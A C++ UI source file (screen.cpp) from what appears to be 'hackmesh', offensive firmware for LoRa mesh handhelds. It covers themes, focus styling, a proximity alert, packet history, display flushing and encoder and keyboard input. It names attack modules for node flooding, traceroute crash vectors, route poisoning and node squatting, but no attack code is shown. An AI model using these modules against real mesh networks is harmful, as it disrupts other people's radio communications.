#include "screen.h"

#ifdef HAS_SCREEN

#include <Arduino.h>
#include <Preferences.h>
#include <Wire.h>
#include <WiFi.h>
#include <lvgl.h>
#include <time.h>

#include <pb_encode.h>

#include "channels.h"
#include "config.h"
#include "control.h"
#include "version.h"  // HACKMESH_GIT_HASH (build git commit)
#include "gps.h"
#include "board.h"  // all pins + BOARD_* capabilities (see include/board.h)
#include "hm_log.h"
#include "hackmesh.pb.h"
#include "hwlock.h"
#include "meshpkt.h"  // upstream-schema packet parse (nanopb, protobufs submodule)
#include <pb_decode.h>
#if HACKMESH_LINUX
// Linux board: display/input come from lv_drivers (kernel framebuffer + evdev),
// not LovyanGFX. See the HACKMESH_LINUX branches in flushCb/screenBegin below.
#include "lv_drivers/display/fbdev.h"
#include "lv_drivers/indev/evdev.h"
#else
#include BOARD_LGFX_HEADER  // display driver config, per board.h
#endif
#include "meshcrypto.h"
#include "power.h"
#include "presets.h"
#include "df.h"
#include "radio.h"
#include "nodedb.h"
#include "audio.h"
#include "sdcap.h"
#include "relay.h"
#include "node_blast/node_blast.h"
#include "trkill/trkill.h"
#include "chat/chat.h"
#include "covert/covert.h"
#include "ghostack/ghostack.h"
#include "routepoison/routepoison.h"
#include "squat/squat.h"

// Merged font (src/hm_font.c): Montserrat ASCII + LVGL FontAwesome symbols +
// Noto Emoji (main blocks). Set as the theme font so every widget - and decoded
// message text - renders symbols and emoji instead of tofu.
// hm_font.c is C, so declare with C linkage (not hm::hm_font).
extern "C" {
LV_FONT_DECLARE(hm_font);
LV_FONT_DECLARE(hm_font_big);  // size-30 Montserrat+Serbian, for the BINGO splash
LV_IMG_DECLARE(hm_splash);     // boot-splash emblem (tools/splash/gen.sh)
}

namespace hm {

// Input pins + board identity come from board.h. The T-Pager's USR1 quick-menu
// button (USR_BTN, GPIO0) is distinct from the encoder press on ROTARY_PRESS;
// boards without USR_BTN compile the quick-menu button polling out.
#if HACKMESH_LINUX
// Linux board: a no-op stand-in for the LovyanGFX display. Actual pixels go to
// /dev/fb0 via lv_drivers fbdev (see flushCb); these methods just let the shared
// screen.cpp compile. init() opens the framebuffer.
struct LinuxGfx {
  void init() { fbdev_init(); }
  void setBrightness(uint8_t) {}
  int width() { return 320; }
  int height() { return 170; }
  void startWrite() {}
  void endWrite() {}
  void setAddrWindow(int, int, int, int) {}
  void writePixels(const uint16_t*, int, bool) {}
  bool getTouch(int*, int*) { return false; }
  void setTouchCalibrate(uint16_t*) {}
};
static LinuxGfx gfx;
#elif defined(BOARD_HAS_GT911)
static LGFX_TDeck gfx;
#else
static LGFX_Pager gfx;
#endif
static lv_disp_draw_buf_t drawBuf;
static lv_disp_drv_t dispDrv;
static lv_color_t *buf1 = nullptr;
static lv_group_t *group = nullptr;
static lv_indev_t *s_encIndev = nullptr, *s_kbIndev = nullptr;  // for modal capture
static lv_obj_t *titleLbl = nullptr;  // persistent "hackmesh" brand (top-left)
static lv_obj_t *statusLbl = nullptr;
static lv_obj_t *battLbl = nullptr;   // top-right battery icon + percentage
static lv_obj_t *modLbl = nullptr;    // keyboard modifier latch indicator (sym/CAP)
static lv_obj_t *rfLbl = nullptr;     // top-bar TX/RX activity indicator (all pages)
static lv_obj_t *gpsLbl = nullptr;    // top-bar GPS status (off=hidden, flashing=no lock)
static lv_obj_t *menuList = nullptr;  // root menu (always present)
static lv_obj_t *logPage = nullptr;   // persistent log view (Back + logList)
static lv_obj_t *logBack = nullptr;
static lv_obj_t *logList = nullptr;   // RF/LOG scroll view
static lv_obj_t *page = nullptr;      // current dynamic sub-page, or null
static lv_obj_t *ddScan = nullptr;    // WiFi-scan results dropdown (WiFi page)
static bool scanPending = false;      // async WiFi.scanNetworks() in flight
static bool logActive = false;        // log page shown -> log lines are nav targets
static lv_obj_t *blastStatus = nullptr;  // live Node Blast running/idle label
static lv_obj_t *blastStartBtn = nullptr, *blastStopBtn = nullptr;
static lv_obj_t *trkillStatus = nullptr;  // live TR-crash running/idle label
static lv_obj_t *gaStatus = nullptr, *rpStatus = nullptr;  // ghostack/routepoison status labels
static lv_obj_t *sqStatus = nullptr;  // squat status label (declared here so killPage can clear it)
static lv_obj_t *trkillStartBtn = nullptr, *trkillStopBtn = nullptr;
static lv_obj_t *swTkTraceroute = nullptr, *swTkRouting = nullptr, *swTkUnion = nullptr, *swTkTel = nullptr, *swTkPool = nullptr;  // crash vectors
static lv_obj_t *chatLog = nullptr;      // chat page message container (polled in screenService)
static lv_obj_t *covertLog = nullptr;    // covert page message container (same poll)
static uint32_t s_chatSeqSeen = 0;       // last chat message seq rendered into chatLog
static uint32_t s_chatSeqToasted = 0;    // last seq toasted (off-page notifications)
static uint32_t s_msgBeepUntil = 0;      // message-beep stop deadline
static lv_obj_t *s_volLbl = nullptr, *s_brightLbl = nullptr;  // System sliders' readouts
static uint32_t s_volTestUntil = 0;      // volume-test blip auto-silence deadline
static lv_obj_t *timeLbl = nullptr;      // live local-time label on the GPS/Time page
static lv_obj_t *s_timeTbl = nullptr;    // GPS/Time live rows (link/fix/position), ticked 1 s
static lv_obj_t *s_netTbl = nullptr;     // Network status live rows, ticked 1 s
static lv_obj_t *s_relayCntLbl = nullptr;  // Relay "forwarded: N" counter, ticked 1 s
static lv_obj_t *dfRssiLbl = nullptr, *dfBar = nullptr;  // live DF readout
static lv_obj_t *dfChart = nullptr;                      // live RSSI-vs-time line chart
static lv_chart_series_t *dfSeries = nullptr;
static lv_obj_t *bingoOverlay = nullptr;  // fullscreen proximity alert
static lv_obj_t *taBingoT = nullptr;
static uint32_t bingoUntil = 0;
static uint32_t s_bingoShownMs = 0;  // when the overlay appeared (dismiss grace period)
static bool bingoDismiss = false;  // set by any UI input while the overlay is up
static bool s_bingoOn = false;  // off by default
static bool s_bingoBeacon = false;  // announce our NodeInfo every 10 s, hop 0/0
static bool s_bingoLowPwr = false;  // beacon: transmit at reduced PA power (proximity)
static bool s_bingoAny = false;     // no RSSI threshold: every direct frame BINGOs
// BINGO history lives in RAM first (no-SD boards too) AND appends to
// /bingo.log when a card is present.
#define BINGO_HIST 24
static char (*s_bingoHist)[64] = nullptr;  // PSRAM (internal RAM is for hot paths)
static int s_bingoHistHead = 0, s_bingoHistCount = 0;
static void bingoHistAdd(const char *line) {
  if (!s_bingoHist) {  // lazy alloc; internal-RAM fallback for no-PSRAM boards
    s_bingoHist = (char(*)[64])heap_caps_malloc(BINGO_HIST * 64, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    if (!s_bingoHist) s_bingoHist = (char(*)[64])malloc(BINGO_HIST * 64);
    if (!s_bingoHist) return;
  }
  strlcpy(s_bingoHist[s_bingoHistHead], line, 64);
  s_bingoHistHead = (s_bingoHistHead + 1) % BINGO_HIST;
  if (s_bingoHistCount < BINGO_HIST) s_bingoHistCount++;
}
// A BINGO line starts with time(nullptr) at capture. On an RTC/NTP/GPS-synced
// board that's a real epoch; on an RTC-less board with no time source it's
// uptime-ish seconds (tiny). Render the leading token as local time ONLY when
// it's in the human range [2020-09-13 .. 2033-05-18] (same >1.6e9 heuristic the
// web app uses); otherwise leave the raw line so a bogus small value is visible
// as-is rather than as a 1970 date.
static void bingoHistFmt(const char *line, char *out, size_t cap) {
  char *end = nullptr;
  unsigned long ep = strtoul(line, &end, 10);
  const char *rest = end;
  while (*rest == ' ') rest++;  // skip the separator after the epoch token
  if (end != line && ep >= 1600000000UL && ep < 2000000000UL) {
    time_t local = (time_t)ep + powerTzMin() * 60;  // stored epoch is UTC
    struct tm t;
    gmtime_r(&local, &t);
    char ts[24];
    strftime(ts, sizeof(ts), "%m-%d %H:%M:%S", &t);
    snprintf(out, cap, "%s  %s", ts, rest);
  } else {
    strlcpy(out, line, cap);  // not a human time — show it verbatim
  }
}
// Request a BINGO dismiss, but ignore input for the first 500 ms so a stray
// trackball pulse / phantom touch can't kill the alert the instant it appears.
static void bingoTryDismiss() {
  if (millis() - s_bingoShownMs > 500) bingoDismiss = true;
}
static int s_bingoThresh = -50;  // dBm: a stronger (>=) DIRECT packet -> BINGO
// Per-node debounce: one node can fire BINGO at most once per 10 minutes.
// (The global 3 s cooldown in screenPush only stops multi-node strobing.)
#define BINGO_NODE_COOLDOWN_MS (10UL * 60 * 1000)
// Sized for a busy conference mesh. With "any direct packet" on (and the beacon /
// DF probes provoking dozens of nodes to reply direct), a 32-slot table filled up
// and its plain-LRU eviction dropped nodes that were STILL cooling down -> they
// re-alerted, i.e. the debounce "stopped working". 256 * 8 B = 2 KiB, cheap.
#define BINGO_SEEN 256
static struct { uint32_t node; uint32_t when; } s_bingoSeen[BINGO_SEEN];
static bool bingoNodeCoolingDown(uint32_t node, uint32_t now) {
  int slot = -1, evict = 0;
  for (int i = 0; i < BINGO_SEEN; i++) {
    if (s_bingoSeen[i].when && s_bingoSeen[i].node == node) { slot = i; break; }
    // Pick an eviction victim, but NEVER drop a node that's still inside its
    // window while a free/expired slot exists — that eviction is what let a
    // still-cooling node re-fire. Empty (when==0) and expired slots are "free";
    // among equally-free (or, if the table is genuinely full, equally-cooling)
    // slots take the oldest (smallest `when`, soonest to expire).
    bool iFree = !s_bingoSeen[i].when || now - s_bingoSeen[i].when >= BINGO_NODE_COOLDOWN_MS;
    bool eFree = !s_bingoSeen[evict].when || now - s_bingoSeen[evict].when >= BINGO_NODE_COOLDOWN_MS;
    if (iFree && !eFree) evict = i;
    else if (iFree == eFree && now - s_bingoSeen[i].when >= now - s_bingoSeen[evict].when) evict = i;
  }
  if (slot < 0) {  // first contact (or reusing a free/expired slot): remember it, let it fire
    s_bingoSeen[evict].node = node;
    s_bingoSeen[evict].when = now;
    return false;
  }
  if (now - s_bingoSeen[slot].when < BINGO_NODE_COOLDOWN_MS) return true;  // still cooling (wrap-safe)
  s_bingoSeen[slot].when = now;  // window expired: re-arm
  return false;
}

// Bright-green focus highlight (outline + glow) so the selected widget is
// obvious. Added per-widget with LV_STATE_FOCUSED, so LVGL shows it only while
// focused and frees it with the object (no dangling on page delete). Init'd in
// screenBegin() once LVGL is up.
static lv_style_t s_rowStyle;        // unified flat "row" look for buttons + menu items
static lv_style_t s_focusStyle;      // clickable widgets: bold green border + fill
static lv_style_t s_focusShadowStyle;  // quick-menu switches: green drop shadow
static lv_style_t s_focusTextStyle;  // read-only rows: just green text (a scroll cursor)
static lv_style_t s_focusKnobStyle;  // lv_switch knob: green ring (drawn last, ON and OFF)
static lv_style_t s_tileOnStyle;     // quick tile ON tint (CHECKED state)
static lv_style_t s_tileOffStyle;    // quick tile OFF look (default state)
static lv_style_t s_editStyle;       // EDITED state: amber ring = wheel edits THIS widget

// ---- UI theme (dark Dracula / light) -----------------------------------------
// Every SURFACE color goes through thm(role) so one palette swap re-skins the
// UI. SIGNAL colors - whose value IS the message - stay fixed literals in both
// themes: attack-running red, TX/RX red/green, RSSI red/yellow/green, battery
// low red, GPS lock/no-lock, the BINGO alert green + the text drawn on it.
// Modal/lock scrims also stay black-translucent in both themes (a dimming
// layer over the UI, not a surface). The LVGL default widget theme stays
// dark in both palettes - switch/slider/dropdown internals keep their purple
// accents either way (deliberate scope cut; all our own rows/labels theme).
enum ThmRole {
  C_BG,        // app background
  C_BG2,       // deep background (chart canvas)
  C_FG,        // primary text
  C_DIM,       // dim captions
  C_DIM2,      // dimmest gray (idle status text)
  C_MUTED,     // muted purple-gray (borders, secondary labels)
  C_TILE,      // row/tile background
  C_TILE_ON,   // focused / tile-on tint
  C_LINE,      // hairlines, meter tracks, other-chat bubbles
  C_ACCENT,    // green: focus, page titles, brand
  C_ACCENT2,   // purple: secondary accents
  C_PINK,
  C_CYAN,
  C_WARN,      // orange: edit-mode ring, modifier indicator
  C_DANGER,    // red: danger confirm border, warn accents
  C_ON_ACCENT, // text drawn on an accent-filled surface (my chat bubble)
  C_COUNT
};
// dark = the original Dracula values (exact visual no-op); light = inverted,
// contrast-tuned (darker hues in the same families so signals stay readable).
static const uint32_t s_theme[2][C_COUNT] = {
  {0x282a36, 0x21222c, 0xf8f8f2, 0x9aa0b0, 0x888888, 0x6272a4, 0x343746,
   0x1e3a24, 0x44475a, 0x50fa7b, 0xbd93f9, 0xff79c6, 0x8be9fd, 0xffb86c,
   0xff5555, 0x282a36},
  {0xf8f8f2, 0xffffff, 0x282a36, 0x6a737d, 0x6a737d, 0x6a737d, 0xeef0f4,
   0xd3f0dc, 0xd0d4dc, 0x1a7f37, 0x6f42c1, 0xb31d66, 0x0e7c86, 0xb35900,
   0xd73a49, 0xffffff},
};
static bool s_lightTheme = false;  // NVS hm-scr/"light"; loaded before styles + splash
static lv_color_t thm(int role) { return lv_color_hex(s_theme[s_lightTheme ? 1 : 0][role]); }
static void themeSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putBool("light", s_lightTheme); p.end(); }
}
// HTTP task -> UI task handoff (LVGL is UI-task-only): screenThemeSet just
// parks the request; screenService applies + persists it.
static volatile int8_t s_themeReq = -1;  // -1 none, else requested light flag
bool screenThemeLight() { return s_lightTheme; }
void screenThemeSet(bool light) { s_themeReq = light ? 1 : 0; }

// The LVGL default theme colors every widget/container we DON'T explicitly style
// (page/card backgrounds, buttons, dropdowns, textareas, switches). Its dark flag
// must follow s_lightTheme, else all of those stay dark in light mode (the "lots of
// dark backgrounds" the light theme missed). Re-callable so a theme switch flips
// the base too; the caller rebuilds the UI afterwards.
static void applyLvBaseTheme() {
  lv_disp_t *disp = lv_disp_get_default();
  if (!disp) return;
  lv_theme_t *th = lv_theme_default_init(disp, lv_palette_main(LV_PALETTE_PURPLE),
                                         lv_palette_main(LV_PALETTE_RED),
                                         !s_lightTheme, &hm_font);  // 3rd arg = dark flag
  lv_disp_set_theme(disp, th);
}

// (Re)build the shared styles from the current palette. Called by screenBegin
// and on a theme flip; lv_style_reset first so re-init doesn't leak the old
// prop array.
static void stylesInit() {
  static bool inited = false;
  if (inited) {
    lv_style_reset(&s_rowStyle);
    lv_style_reset(&s_focusStyle);
    lv_style_reset(&s_focusShadowStyle);
    lv_style_reset(&s_focusTextStyle);
    lv_style_reset(&s_focusKnobStyle);
    lv_style_reset(&s_tileOnStyle);
    lv_style_reset(&s_tileOffStyle);
    lv_style_reset(&s_editStyle);
  }
  inited = true;
  // One flat "row" look shared by sub-page buttons (addBtn) AND the root menu
  // items, so menus and submenus match instead of raised-vs-list. Card
  // color, left-aligned text, no shadow/border - clean list rows.
  lv_style_init(&s_rowStyle);
  lv_style_set_bg_color(&s_rowStyle, thm(C_TILE));
  lv_style_set_bg_opa(&s_rowStyle, LV_OPA_COVER);
  lv_style_set_radius(&s_rowStyle, 8);
  // A subtle muted edge so interactive rows (menu items, buttons, dropdowns,
  // inputs) clearly read as actionable vs the bare dim read-only labels.
  lv_style_set_border_color(&s_rowStyle, thm(C_MUTED));
  lv_style_set_border_width(&s_rowStyle, 1);
  lv_style_set_border_opa(&s_rowStyle, LV_OPA_COVER);
  lv_style_set_shadow_width(&s_rowStyle, 0);
  lv_style_set_text_color(&s_rowStyle, thm(C_FG));
  lv_style_set_pad_hor(&s_rowStyle, 12);
#if defined(BOARD_HAS_GT911)
  lv_style_set_pad_ver(&s_rowStyle, 16);  // touch board (T-Deck): fat-finger targets
#else
  lv_style_set_pad_ver(&s_rowStyle, 9);   // T-Pager stays compact (wheel nav)
#endif
  // Bright-green focus highlight applied per-widget by focusable(). Use a BORDER
  // (drawn inside the widget's own bounds) plus a green bg tint - NOT outline or
  // shadow, which draw outside the widget and bleed onto tightly-stacked neighbors.
  lv_style_init(&s_focusStyle);
  lv_style_set_border_color(&s_focusStyle, thm(C_ACCENT));
  lv_style_set_border_width(&s_focusStyle, 3);
  lv_style_set_border_opa(&s_focusStyle, LV_OPA_COVER);
  lv_style_set_bg_color(&s_focusStyle, thm(C_TILE_ON));
  lv_style_set_bg_opa(&s_focusStyle, LV_OPA_COVER);
  lv_style_set_outline_width(&s_focusStyle, 0);  // kill the theme's default focus outline
  // Quick-menu switches: the border+fill focus cue is invisible on a switch's
  // small track - give them a green drop shadow instead. (Shadows draw OUTSIDE
  // the widget, so this is only for spaced-out rows like the quick menu, not
  // the tightly stacked list rows.)
  lv_style_init(&s_focusShadowStyle);
  lv_style_set_shadow_width(&s_focusShadowStyle, 16);
  lv_style_set_shadow_color(&s_focusShadowStyle, thm(C_ACCENT));
  lv_style_set_shadow_opa(&s_focusShadowStyle, LV_OPA_60);
  // Read-only rows: a subtle green-text cursor (no border/fill - not a button).
  lv_style_init(&s_focusTextStyle);
  lv_style_set_text_color(&s_focusTextStyle, thm(C_ACCENT));
  lv_style_set_outline_width(&s_focusTextStyle, 0);
  // lv_switch knob: the main-part focus ring sits UNDER the switch's indicator
  // (a checked switch draws its opaque indicator over the whole track; the knob
  // is drawn LAST, in both states) — ring the knob so focused switches show the
  // cue whether ON or OFF.
  lv_style_init(&s_focusKnobStyle);
  lv_style_set_border_color(&s_focusKnobStyle, thm(C_ACCENT));
  lv_style_set_border_width(&s_focusKnobStyle, 3);
  lv_style_set_border_opa(&s_focusKnobStyle, LV_OPA_COVER);
  // Edit-mode cue (LV_STATE_EDITED): while a widget is in edit mode the wheel
  // changes the widget itself (textarea cursor, slider value, log scroll)
  // instead of moving focus — ring it amber so the mode is visible (the exit
  // is an encoder long-press, otherwise undiscoverable). Added in focusable()
  // AFTER s_focusStyle so amber wins over the green focus border.
  lv_style_init(&s_editStyle);
  lv_style_set_border_color(&s_editStyle, thm(C_WARN));
  lv_style_set_border_width(&s_editStyle, 3);
  lv_style_set_border_opa(&s_editStyle, LV_OPA_COVER);
  // Quick-tile state styles — SHARED, not local: local lv_obj_set_style_* always
  // outranks shared styles, which is why the focus ring never showed on tiles.
  // Add order decides conflicts: FOCUSED (added later, in quickTile) wins over
  // the ON/OFF tints; ON tint wins over OFF.
  lv_style_init(&s_tileOffStyle);
  lv_style_set_bg_opa(&s_tileOffStyle, LV_OPA_COVER);
  lv_style_set_bg_color(&s_tileOffStyle, thm(C_TILE));
  lv_style_set_border_width(&s_tileOffStyle, 1);
  lv_style_set_border_opa(&s_tileOffStyle, LV_OPA_COVER);
  lv_style_set_border_color(&s_tileOffStyle, thm(C_MUTED));
  lv_style_init(&s_tileOnStyle);
  lv_style_set_bg_color(&s_tileOnStyle, thm(C_TILE_ON));
  lv_style_set_border_color(&s_tileOnStyle, thm(C_ACCENT));
}

static void focusable(lv_obj_t *o) {
  lv_group_add_obj( group, o);  // spacing keeps the bulk sed off this one line
  lv_obj_add_flag(o, LV_OBJ_FLAG_SCROLL_ON_FOCUS);  // switches/sliders lack it by default
  lv_obj_remove_style(o, &s_focusStyle, (lv_style_selector_t)LV_PART_ANY | LV_STATE_ANY);
  lv_obj_add_style(o, &s_focusStyle, LV_STATE_FOCUSED);  // remove-then-add = idempotent
  lv_obj_add_style(o, &s_editStyle, LV_STATE_EDITED);  // amber ring while in edit mode
}
// A read-only row that's still a focus STOP (so the wheel can scroll long text)
// but is NOT clickable and doesn't look like a button - subtle green-text cursor.
static void focusStop(lv_obj_t *o) {
  lv_group_add_obj( group, o);
  lv_obj_clear_flag(o, LV_OBJ_FLAG_CLICKABLE);
  lv_obj_clear_flag(o, LV_OBJ_FLAG_SCROLLABLE);     // never editable/scrollable -> a press
                                                    // can't put the encoder into edit-mode
                                                    // (which trapped focus on the row)
  lv_obj_add_flag(o, LV_OBJ_FLAG_SCROLL_ON_FOCUS);  // scroll the page to this row on focus
                                                    // (labels lack it by default; buttons have it)
  lv_obj_remove_style(o, &s_focusTextStyle, (lv_style_selector_t)LV_PART_ANY | LV_STATE_ANY);
  lv_obj_add_style(o, &s_focusTextStyle, LV_STATE_FOCUSED);
}
// Focus memory: each menu remembers which item was last opened, so pressing Back
// re-selects it instead of snapping to the top. Set by child openers, read by the
// parent opener via focusIdx().
static int s_rootFocus = 0, s_utilsFocus = 0, s_attackFocus = 0, s_meshFocus = 0, s_netFocus = 0, s_setFocus = 0;
static lv_event_cb_t s_backCb = nullptr;  // current page's Back action (for Backspace)
// Packet history store - RF frames live here (raw bytes verbatim + meta), shown
// on the Packets page. Declared up top: killPage/screenService reference it.
struct PktInfo { int rssi; float snr; uint16_t len; uint8_t bytes[256]; };
struct PktEntry { PktInfo pi; uint32_t ms; uint8_t dir; uint8_t dups; char label[84]; };
#define PKT_RING 24
static PktEntry s_pkts[PKT_RING];
static int s_pktHead = 0, s_pktCount = 0;
static bool s_pktsActive = false;    // viewing the Packets page -> defer rebuilds
static lv_obj_t *s_pktBody = nullptr;  // detail breakdown container (in-place refresh)
static lv_obj_t *s_pktBar = nullptr;   // detail action bar
static uint32_t s_pktsDirtyAt = 0;   // last change; screenService rebuilds 500 ms
                                     // after the LAST frame (not per-frame)
// Packets-page filters (static so they survive the periodic openPkts() rebuild).
static uint8_t s_pktFDir = 0;        // 0=all, 1=RX, 2=TX (matches Frame::Dir values)
static int16_t s_pktFChan = -1;      // -1=all, else channel-hash byte (header byte 13)
static bool s_hdrFocus = false;  // page header IS a focus stop (wheel can scroll
                                 // to the very top) - focusIdx skips it
static void focusIdx(int i) {  // focus the i-th focusable row AFTER the header
  // lv_ll nodes store the element (here an lv_obj_t*) at the node's offset 0, with
  // the prev/next meta AFTER it, so _lv_ll_get_head/next yield the NODE, not the
  // object -- the object is *(lv_obj_t**)node (LVGL's own _LV_LL_READ does `*i`).
  // The node must still be what we pass to _lv_ll_get_next to advance the walk.
  int idx = 0, target = i + (s_hdrFocus ? 1 : 0);
  for (void *node = _lv_ll_get_head(&group->obj_ll); node;
       node = _lv_ll_get_next(&group->obj_ll, node)) {
    if (idx++ == target) { lv_group_focus_obj(*(lv_obj_t **)node); return; }
  }
  void *head = _lv_ll_get_head(&group->obj_ll);
  if (idx && head) lv_group_focus_obj(*(lv_obj_t **)head);  // clamp to first
}

// ---- display flush (shared SPI bus - must hold spiLock) ----------------------
// Full-frame shadow in PSRAM for the web screen mirror (/api/screen): every
// flushed rect is mirrored here, so the HTTP side can read a whole frame
// without touching the display bus. Allocated in screenBegin (W*H*2 bytes).
// s_shadowMux guards writes (flush) vs reads (snapshot); s_snap is the stable
// copy actually served — streaming the LIVE shadow tore visibly mid-frame.
static uint16_t *s_shadow = nullptr;
static uint16_t *s_snap = nullptr;
static uint8_t *s_rle = nullptr;  // RLE16-compressed wire frame (see screenShadowFrame)
static SemaphoreHandle_t s_shadowMux = nullptr;
static int s_shadowW = 0, s_shadowH = 0;
static void flushCb(lv_disp_drv_t *drv, const lv_area_t *area, lv_color_t *px) {
  int w = area->x2 - area->x1 + 1, h = area->y2 - area->y1 + 1;
#if HACKMESH_LINUX
  fbdev_flush(drv, area, px);  // lv_drivers writes the rect to /dev/fb0 (calls flush_ready)
#else
  if (xSemaphoreTake(spiLock(), pdMS_TO_TICKS(100)) == pdTRUE) {
    gfx.startWrite();
    gfx.setAddrWindow(area->x1, area->y1, w, h);
    gfx.writePixels((uint16_t *)px, w * h, true);  // swap 565 for LVGL
    gfx.endWrite();
    xSemaphoreGive(spiLock());
  }
#endif
  if (s_shadow && xSemaphoreTake(s_shadowMux, pdMS_TO_TICKS(10)) == pdTRUE) {
    // mirror the rect (native 565 LE; the swap above is display-only)
    for (int y = 0; y < h; y++)
      memcpy(s_shadow + (area->y1 + y) * s_shadowW + area->x1, px + (size_t)y * w, (size_t)w * 2);
    xSemaphoreGive(s_shadowMux);
  }
  lv_disp_flush_ready(drv);
}

// ---- rotary encoder (LVGL ENCODER) - interrupt-driven quadrature ------------
// The old decoder only sampled inside the LVGL read callback (~30 ms) and only
// counted transitions out of the two detent states, so fast turns dropped edges
// and the wheel felt unreliable. Decode on a pin-change ISR with Ben Buxton's
// full-step state table instead: exactly one step per detent, bounce/illegal
// transitions rejected, and the read callback just drains the accumulator.
static volatile int32_t encAccum = 0;  // nav steps drained by encReadCb (both boards)
#if defined(BOARD_HAS_TRACKBALL)
// T-Deck: no rotary wheel - the trackball's 4 direction lines pulse like an
// encoder, but MANY pulses per nudge. Accumulate and emit one nav step only
// every TB_STEP pulses (signed: prev-/next+, so a direction change cancels) -
// otherwise the focus flies across the UI. Tune TB_STEP on the bench.
static volatile int32_t tbAcc = 0;
static void IRAM_ATTR tbPrevISR() { if (--tbAcc <= -TB_STEP) { tbAcc = 0; encAccum--; } }
static void IRAM_ATTR tbNextISR() { if (++tbAcc >=  TB_STEP) { tbAcc = 0; encAccum++; } }
#else
#define R_START 0x0
#define R_CW_FINAL 0x1
#define R_CW_BEGIN 0x2
#define R_CW_NEXT 0x3
#define R_CCW_BEGIN 0x4
#define R_CCW_FINAL 0x5
#define R_CCW_NEXT 0x6
#define DIR_CW 0x10
#define DIR_CCW 0x20
static const uint8_t encTable[7][4] = {
    {R_START, R_CW_BEGIN, R_CCW_BEGIN, R_START},
    {R_CW_NEXT, R_START, R_CW_FINAL, R_START | DIR_CW},
    {R_CW_NEXT, R_CW_BEGIN, R_START, R_START},
    {R_CW_NEXT, R_CW_BEGIN, R_CW_FINAL, R_START},
    {R_CCW_NEXT, R_START, R_CCW_BEGIN, R_START},
    {R_CCW_NEXT, R_CCW_FINAL, R_START, R_START | DIR_CCW},
    {R_CCW_NEXT, R_CCW_FINAL, R_CCW_BEGIN, R_START},
};
static volatile uint8_t encState = R_START;
static void IRAM_ATTR encISR() {
  uint8_t pins = (digitalRead(ROTARY_A) << 1) | digitalRead(ROTARY_B);
  encState = encTable[encState & 0x0f][pins];
  uint8_t dir = encState & 0x30;
  if (dir == DIR_CW) encAccum--;  // wheel wired reversed on the T-Pager
  else if (dir == DIR_CCW) encAccum++;
}
#endif
// Quick-menu triggers: the USR1 button edge (polled in screenService) and the
// '@' hotkey on the T-Deck (kbReadCb) — there is no encoder long-press path.
// Related ghost-click guard: unlockNow() calls lv_indev_wait_release() on the
// encoder, because re-binding it to the page group mid-hold would otherwise
// fire a long-press and, on release, CLICK whatever was focused at lock time.
// (History: this replaced the old "lie held" phase machine, which zeroed wheel
// diffs and ate the next press — users read that as the wheel dying.)
static bool screenWake();  // auto-sleep wake (defined below, after s_brightness)
static void encReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  noInterrupts();
  int32_t d = encAccum;
  encAccum = 0;
  interrupts();
  bool press = digitalRead(ROTARY_PRESS) == LOW;
  if ((d || press) && screenWake()) {  // asleep: this turn/press only wakes the panel
    data->enc_diff = 0;
    data->state = LV_INDEV_STATE_RELEASED;
    return;
  }
  if (bingoOverlay) {  // BINGO up: any wheel turn/press dismisses it; don't leak to the page
    if (d || press) bingoTryDismiss();
    data->enc_diff = 0;
    data->state = LV_INDEV_STATE_RELEASED;
    return;
  }
  // Pure pass-through: the encoder/ball drives LVGL natively. Ball-open + ball-scroll
  // of a dropdown works this way (LVGL enters edit-mode on the press). We do NOT try
  // to make the ball scroll a TOUCH-opened dropdown here — every attempt to grab/drive
  // an already-open list from this read_cb raced LVGL's own open/close state and
  // produced instaclose / phantom-open glitches. Touch-opened dropdowns are selected
  // by touch (tap an option); rolling the ball just navigates as usual. If ball-scroll
  // of a touch-opened list is wanted, it needs to be done on-bench with indev logging.
  data->enc_diff = (int16_t)d;
  data->state = press ? LV_INDEV_STATE_PRESSED : LV_INDEV_STATE_RELEASED;
}

// ---- TCA8418 keyboard (LVGL KEYPAD) -----------------------------------------
static void i2cWrite(uint8_t addr, uint8_t reg, uint8_t val) {
  Wire.beginTransmission(addr);
  Wire.write(reg);
  Wire.write(val);
  Wire.endTransmission();
}
static uint8_t i2cRead(uint8_t addr, uint8_t reg) {
  Wire.beginTransmission(addr);
  Wire.write(reg);
  Wire.endTransmission(false);
  Wire.requestFrom((int)addr, 1);
  return Wire.available() ? Wire.read() : 0;
}
static void kbBegin() {
#if defined(TDECK_KB_ADDR)
  // T-Deck: the keyboard is a self-contained I2C MCU (addr TDECK_KB_ADDR) that
  // already returns ASCII - no matrix/config here. It's powered by KB_POWERON,
  // driven HIGH in powerBegin(). Nothing to init.
#else
  // T-Pager matrix = 4 rows x 10 cols. Rows on KP_GPIO1 (0x0F), cols 0-7 on
  // KP_GPIO2 (0xFF), cols 8-9 on KP_GPIO3 (0x03). The old 0xFF/0xFF/0x00 config
  // enabled 8 rows and DROPPED cols 8-9, so keys on those cols ('l', 'p', SYM,
  // BSP, space...) never scanned. (KEY_EVENT number is always row*10+col+1.)
  i2cWrite(TCA8418_ADDR, 0x1D, 0x0F);  // KP_GPIO1: rows 0-3
  i2cWrite(TCA8418_ADDR, 0x1E, 0xFF);  // KP_GPIO2: cols 0-7
  i2cWrite(TCA8418_ADDR, 0x1F, 0x03);  // KP_GPIO3: cols 8-9
  i2cWrite(TCA8418_ADDR, 0x01, 0x01);  // CFG: key-event interrupt enable
#endif
}

// T-Pager keymap (from firmware TLoraPagerKeyboard). Index = key number - 1;
// columns = [base, shift, sym]. Control codes: 0x08 BSP, 0x09 TAB, 0x0d SELECT,
// 0x1b ESC, 0xAB backlight-toggle. 0 = no output. SYM/SHIFT are modifier keys.
static const unsigned char kbMap[31][3] = {
    {'q', 'Q', '1'},  {'w', 'W', '2'},  {'e', 'E', '3'},  {'r', 'R', '4'},
    {'t', 'T', '5'},  {'y', 'Y', '6'},  {'u', 'U', '7'},  {'i', 'I', '8'},
    {'o', 'O', '9'},  {'p', 'P', '0'},  {'a', 'A', '*'},  {'s', 'S', '/'},
    {'d', 'D', '+'},  {'f', 'F', '-'},  {'g', 'G', '='},  {'h', 'H', ':'},
    {'j', 'J', '\''}, {'k', 'K', '"'},  {'l', 'L', '@'},  {0x0d, 0, 0x09},
    {0, 0, 0},        {'z', 'Z', '_'},  {'x', 'X', '$'},  {'c', 'C', ';'},
    {'v', 'V', '?'},  {'b', 'B', '!'},  {'n', 'N', ','},  {'m', 'M', '.'},
